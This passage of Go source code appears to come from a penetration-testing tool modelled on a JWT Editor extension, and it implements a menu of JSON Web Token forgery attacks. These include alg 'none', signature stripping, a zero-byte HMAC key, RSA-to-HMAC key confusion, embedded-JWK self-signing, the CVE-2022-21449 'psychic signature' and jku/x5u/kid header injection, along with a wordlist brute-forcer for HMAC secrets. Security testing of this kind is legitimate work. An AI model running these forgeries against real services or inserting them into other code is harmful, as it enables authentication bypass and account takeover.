	Token       string `json:"token"`
	Kind        string `json:"kind"`
	Description string `json:"description"`
	HeaderJSON  string `json:"headerJson"`
	Alg         string `json:"alg"`
	Error       string `json:"error"`
}

// jwtAttack implements the JWT Editor attack menu. keys resolves a stored key by id.
func jwtAttack(in JWTAttackInput, keys func(id string) (JWTKey, bool)) JWTAttackResult {
	res := JWTAttackResult{Kind: in.Kind}
	parts := jwtParse(in.Token)
	if parts.Error != "" {
		res.Error = parts.Error
		return res
	}
	if parts.Kind != "JWS" {
		res.Error = "attacks apply to JWS tokens (this one is a JWE)"
		return res
	}
	input := parts.HeaderB64 + "." + parts.PayloadB64
	_ = input
	lookup := func(id string) (JWTKey, bool) {
		if keys == nil {
			return JWTKey{}, false
		}
		return keys(id)
	}
	alg := strings.TrimSpace(in.Alg)
	switch strings.ToLower(strings.TrimSpace(in.Kind)) {
	case "none":
		if alg == "" {
			alg = "none"
		}
		hdr := jwtBuildHeader(`{"typ":"JWT"}`, map[string]any{"alg": alg})
		h := jwtB64uEnc([]byte(hdr))
		res.Token = h + "." + parts.PayloadB64 + "."
		res.HeaderJSON = hdr
		res.Alg = alg
		res.Description = "alg set to \"" + alg + "\" and the signature stripped (JWS 'none' algorithm)"
	case "strip":
		res.Token = parts.HeaderB64 + "." + parts.PayloadB64
		res.HeaderJSON = parts.HeaderJSON
		res.Alg = parts.Alg
		res.Description = "signature segment removed entirely (two-part token)"
	case "empty-key":
		if alg == "" {
			alg = "HS256"
		}
		if !strings.HasPrefix(alg, "HS") {
			res.Error = "the empty-key attack needs an HS256/384/512 algorithm"
			return res
		}
		hdr := jwtBuildHeader(parts.HeaderJSON, map[string]any{"alg": alg})
		h := jwtB64uEnc([]byte(hdr))
		// upstream: Attacks.EMPTY_KEY = new byte[64]
		sig, err := jwtSignRaw(JWTKey{ID: "empty", Kind: "oct", Kty: "oct", PrivatePEM: string(pem.EncodeToMemory(&pem.Block{Type: "OCTET KEY", Bytes: make([]byte, 64)}))}, alg, []byte(h+"."+parts.PayloadB64))
		if err != nil {
			res.Error = err.Error()
			return res
		}
		res.Token = h + "." + parts.PayloadB64 + "." + jwtB64uEnc(sig)
		res.HeaderJSON, res.Alg = hdr, alg
		res.Description = "signed " + alg + " with a 64-byte all-zero HMAC key (CVE-2019-20933 pattern)"
	case "key-confusion":
		if alg == "" {
			alg = "HS256"
		}
		if !strings.HasPrefix(alg, "HS") {
			res.Error = "algorithm confusion signs with an HMAC algorithm (HS256/384/512)"
			return res
		}
		var pubPEM string
		var err error
		if k, ok := lookup(in.KeyID); ok {
			pubPEM, err = jwtPublicPEM(k)
			if err != nil {
				res.Error = "key " + in.KeyID + " has no public key PEM: " + err.Error()
				return res
			}
		} else if v, ok := jwtHeaderString(parts.HeaderJSON, "jwk"); ok {
			k, kerr := jwtKeyFromJWK(v)
			if kerr != nil {
				res.Error = "embedded jwk in the token cannot be used: " + kerr.Error()
				return res
			}
			pubPEM, err = jwtPublicPEM(k)
			if err != nil {
				res.Error = err.Error()
				return res
			}
		} else {
			res.Error = "pick an RSA/EC key in the key store (the server's public key) to sign the confusion token"
			return res
		}
		if strings.EqualFold(strings.TrimSpace(in.Param), "crlf") {
			pubPEM = strings.ReplaceAll(strings.ReplaceAll(pubPEM, "\r\n", "\n"), "\n", "\r\n")
		}
		hdr := `{"typ":"JWT","alg":"` + alg + `"}`
		h := jwtB64uEnc([]byte(hdr))
		octKey := JWTKey{ID: "pubkey", Kind: "oct", Kty: "oct", PrivatePEM: string(pem.EncodeToMemory(&pem.Block{Type: "OCTET KEY", Bytes: []byte(pubPEM)}))}
		sig, err := jwtSignRaw(octKey, alg, []byte(h+"."+parts.PayloadB64))
		if err != nil {
			res.Error = err.Error()
			return res
		}
		res.Token = h + "." + parts.PayloadB64 + "." + jwtB64uEnc(sig)
		res.HeaderJSON, res.Alg = hdr, alg
		res.Description = "alg changed to " + alg + " and signed with the public key PEM bytes as the HMAC secret"
	case "embedded-jwk":
		k, ok := lookup(in.KeyID)
		if !ok {
			res.Error = "pick a key to embed in the jwk header"
			return res
		}
		if alg == "" {
			alg = k.Alg
		}
		jwk, err := jwtJWK(k, !k.PublicOnly)
		if err != nil {
			res.Error = err.Error()
			return res
		}
		if k.PublicOnly {
			jwk, err = jwtJWK(k, false)
			if err != nil {
				res.Error = err.Error()
				return res
			}
		}
		hdr := jwtBuildHeader(`{"typ":"JWT"}`, map[string]any{"alg": alg, "kid": k.ID, "jwk": jwk})
		h := jwtB64uEnc([]byte(hdr))
		sig, err := jwtSignRaw(k, alg, []byte(h+"."+parts.PayloadB64))
		if err != nil {
			res.Error = err.Error()
			return res
		}
		res.Token = h + "." + parts.PayloadB64 + "." + jwtB64uEnc(sig)
		res.HeaderJSON, res.Alg = hdr, alg
		res.Description = "signed with key " + k.ID + " and its JWK embedded in the header (self-signed token)"
	case "psychic":
		if alg == "" {
			alg = "ES256"
		}
		if !strings.HasPrefix(alg, "ES") {
			res.Error = "the psychic signature attack needs ES256/ES384/ES512"
			return res
		}
		hdr := jwtBuildHeader(`{"typ":"JWT"}`, map[string]any{"alg": alg})
		h := jwtB64uEnc([]byte(hdr))
		// upstream: 0x30 0x04 0x02 0x00 0x02 0x00 (CVE-2022-21449)
		zeroSig := []byte{0x30, 0x04, 0x02, 0x00, 0x02, 0x00}
		res.Token = h + "." + parts.PayloadB64 + "." + jwtB64uEnc(zeroSig)
		res.HeaderJSON, res.Alg = hdr, alg
		res.Description = "ECDSA signature of a zero-length DER sequence (CVE-2022-21449 'psychic signatures')"
	case "jku", "x5u":
		host := strings.TrimSpace(in.Param)
		if host == "" {
			res.Error = "give the " + in.Kind + " value — a hostname (or full URL) the target will fetch"
			return res
		}
		url := host
		if !strings.Contains(host, "://") {
			if strings.EqualFold(in.Kind, "jku") {
				url = "https://" + host + "/jwks.json"
			} else {
				url = "https://" + host + "/cert.pem"
			}
		}
		hdr := jwtBuildHeader(parts.HeaderJSON, map[string]any{in.Kind: url})
		h := jwtB64uEnc([]byte(hdr))
		res.Token = h + "." + parts.PayloadB64 + "." + parts.SignatureB64
		res.HeaderJSON, res.Alg = hdr, parts.Alg
		res.Description = in.Kind + " set to " + url + " with the original signature kept (does the server fetch it?)"
	case "kid":
		if strings.TrimSpace(in.Param) == "" {
			res.Error = "give the kid value to inject"
			return res
		}
		hdr := jwtBuildHeader(parts.HeaderJSON, map[string]any{"kid": in.Param})
		h := jwtB64uEnc([]byte(hdr))
		res.Token = h + "." + parts.PayloadB64 + "." + parts.SignatureB64
		res.HeaderJSON, res.Alg = hdr, parts.Alg
		res.Description = "kid header set to " + in.Param + " with the original signature kept"
	default:
		res.Error = fmt.Sprintf("unknown attack %q — none | strip | empty-key | key-confusion | embedded-jwk | psychic | jku | x5u | kid", in.Kind)
	}
	return res
}

func jwtHeaderString(headerJSON, key string) (string, bool) {
	var m map[string]any
	if err := json.Unmarshal([]byte(headerJSON), &m); err != nil {
		return "", false
	}
	v, ok := m[key]
	if !ok {
		return "", false
	}
	b, err := json.Marshal(v)
	if err != nil {
		return "", false
	}
	return string(b), true
}

// ---- weak HMAC secret (operations/weak) ----

var (
	jwtSecretsOnce sync.Once
	jwtSecretList  []string
)

// jwtWeakSecrets loads the embedded wallarm jwt-secrets list (the same wordlist the upstream
// extension bundles as jwt.secrets.list.txt).
func jwtWeakSecrets() []string {
	jwtSecretsOnce.Do(func() {
		out := []string{}
		zr, err := gzip.NewReader(bytes.NewReader(jwtSecretsGz))
		if err != nil {
			jwtSecretList = out
			return
		}
		defer zr.Close()
		zr.Multistream(true)
		raw, err := io.ReadAll(zr)
		if err != nil || len(raw) == 0 {
			jwtSecretList = out
			return
		}
		for _, line := range strings.Split(string(raw), "\n") {
			line = strings.TrimRight(line, "\r")
			if line == "" {
				continue
			}
			out = append(out, line)
		}
		jwtSecretList = out
	})
	return jwtSecretList
}

type JWTBruteResult struct {
	Found   bool   `json:"found"`
	Secret  string `json:"secret"`
	Tried   int    `json:"tried"`
	Alg     string `json:"alg"`
	Error   string `json:"error"`
	ListLen int    `json:"listLen"`
}

// jwtBruteSecret cracks an HMAC-signed JWS against a wordlist (default: the embedded list).
func jwtBruteSecret(token string, extra []string, limit int) JWTBruteResult {
	res := JWTBruteResult{}
	parts := jwtParse(token)
	if parts.Error != "" {
		res.Error = parts.Error
		return res
	}
	alg := parts.Alg
	if !strings.HasPrefix(alg, "HS") {
		res.Error = "the weak-secret attack only applies to HMAC (HS256/HS384/HS512) tokens — this one is " + alg
		return res
	}
	h, _, ok := jwtHashFor(alg)
	if !ok {
		res.Error = "unsupported algorithm " + alg
		return res
	}
	sig, err := jwtB64uDec(parts.SignatureB64)
	if err != nil || len(sig) == 0 {
		res.Error = "the token has no signature to check against"
		return res
	}
	res.Alg = alg
	input := []byte(parts.HeaderB64 + "." + parts.PayloadB64)
	list := jwtWeakSecrets()
	res.ListLen = len(list)
	try := func(secret string) bool {
		mac := hmac.New(h.New, []byte(secret))
		mac.Write(input)
		res.Tried++
		return hmac.Equal(mac.Sum(nil), sig)
	}
	if limit <= 0 || limit > len(list) {
		limit = len(list)
	}
	for i, sec := range list {
		if i >= limit {
			break
		}
		if try(sec) {
			res.Found, res.Secret = true, sec
			return res
		}
	}
	for _, sec := range extra {
		if try(sec) {
			res.Found, res.Secret = true, sec
			return res
		}
	}
	// empty secret last (some deployments sign with "") — only when the whole list was tried, so a
	// small limit stays a small limit.
	if limit == len(list) && try("") {
		res.Found = true
	}
	return res
}

// jwtWeakSecretFile lets a test (or an operator with a bigger list) add a wordlist from disk.
func jwtWeakSecretExtra(path string) []string {
	if strings.TrimSpace(path) == "" {
		return nil
	}
	raw, err := os.ReadFile(path)
	if err != nil {
		return nil
	}
	out := []string{}
	for _, line := range strings.Split(string(raw), "\n") {
		line = strings.TrimRight(line, "\r")
		if line != "" {
			out = append(out, line)
		}
	}
	return out
}
